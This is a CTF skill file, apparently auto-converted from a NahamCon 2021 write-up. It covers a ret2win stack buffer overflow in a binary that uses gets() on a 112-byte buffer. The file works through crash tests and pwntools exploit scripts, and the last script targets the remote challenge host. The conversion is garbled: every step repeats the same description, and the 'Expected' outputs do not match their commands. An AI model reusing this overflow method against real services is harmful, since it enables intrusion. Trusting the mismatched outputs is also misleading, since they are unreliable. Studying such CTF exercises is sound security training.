---
id: challenge-ret2win-7aa3be
name: ret2win (cd5481)
description: The main function: And what do we have to do? We have to return to the win() function, which in short reads from a flag.txt file. We can try and do this with pwntools!
category: pwn
triggers: [ret2win, mitigations, unknown]
tools: [python, pwntools, gdb, file]
artifacts: [.txt]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: xnomas-nahamcon-2021-writeups-be350abb553c
source_type: challenge
version: 1.0.0
level: advanced
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# ret2win

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `xnomas-nahamcon-2021-writeups-be350abb553c.json` (`TECH-9DC2BB8A1A190EC1`)
**Source validation:** `imported`

## When to use

- ret2win
- mitigations
- Unknown

## Steps

### 1. Disassembly

The main function: And what do we have to do? We have to return to the win() function, which in short reads from a flag.txt file. We can try and do this with pwntools!

```bash
main(void) {
	vuln();
	puts("Nope :(");
	return 0;
}
```

**Expected:** return to the win() function, which in short reads from a flag.

### 2. Disassembly (command 2)

The main function: And what do we have to do? We have to return to the win() function, which in short reads from a flag.txt file. We can try and do this with pwntools!

```bash
void vuln(void)
{
	char input[112];

	printf("Can you overflow this?: ");
	gets(input);
	return;
}
```

**Expected:** return to the win() function, which in short reads from a flag.

### 3. Proof of Concept

First I tried calling: After some experimenting with gdb and dmesg, I got the following in gdb:

```bash
python3 -c "print('A'*112)" | ./ret2basic
```

**Expected:** Code: Unable to access opcode bytes at RIP 0x4141414117.

### 4. Proof of Concept (command 2)

First I tried calling: After some experimenting with gdb and dmesg, I got the following in gdb:

```bash
python3 -c "print('A'*120)" | ./ret2basic
Can you overflow this?: free(): invalid pointer
Aborted

python3 -c "print('A'*135)" | ./ret2basic
Can you overflow this?: Segmentation fault
```

**Expected:** Code: Unable to access opcode bytes at RIP 0x4141414117.

### 5. Proof of Concept (command 3)

First I tried calling: After some experimenting with gdb and dmesg, I got the following in gdb:

```bash
python3 -c "print('A'*125)" | ./ret2basic
Can you overflow this?: Segmentation fault
```

**Expected:** Code: Unable to access opcode bytes at RIP 0x4141414117.

### 6. Exploitation

Testing that our offset of 120 is correct:

```python
#!/usr/bin/env python3

from pwn import *

offset = 120

elf = ELF('./ret2basic')
p = elf.process()

print(p.recvuntil(": "))

payload = [
	b'A'*offset,
	b'BB'
] 

payload = b''.join(payload)

p.sendline(payload)
p.interactive()
```

**Expected:** [ 6605.507489] ret2basic[3356]: segfault at 4242 ip 0000000000004242 sp 00007ffec4e5da80 error 14 in ret2basic[400000+1000]

### 7. Exploitation (command 2)

Testing that our offset of 120 is correct:

```python
#!/usr/bin/env python3

from pwn import *

offset = 120

elf = ELF('./ret2basic')
p = elf.process()

print(p.recvuntil(": "))

payload = [
	b'A'*offset,
	p64(elf.symbols['win'])
] 

payload = b''.join(payload)

p.sendline(payload)
p.interactive()
```

**Expected:** [ 6605.507489] ret2basic[3356]: segfault at 4242 ip 0000000000004242 sp 00007ffec4e5da80 error 14 in ret2basic[400000+1000]

### 8. Exploitation (command 3)

Testing that our offset of 120 is correct:

```python
#!/usr/bin/env python3

from pwn import *

offset = 120

elf = ELF('./ret2basic')
p = remote('challenge.nahamcon.com',30413)

print(p.recvuntil(": "))

payload = [
	b'A'*offset,
	p64(elf.symbols['win'])
] 

payload = b''.join(payload)

p.sendline(payload)
p.interactive()
```

**Expected:** [ 6605.507489] ret2basic[3356]: segfault at 4242 ip 0000000000004242 sp 00007ffec4e5da80 error 14 in ret2basic[400000+1000]

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
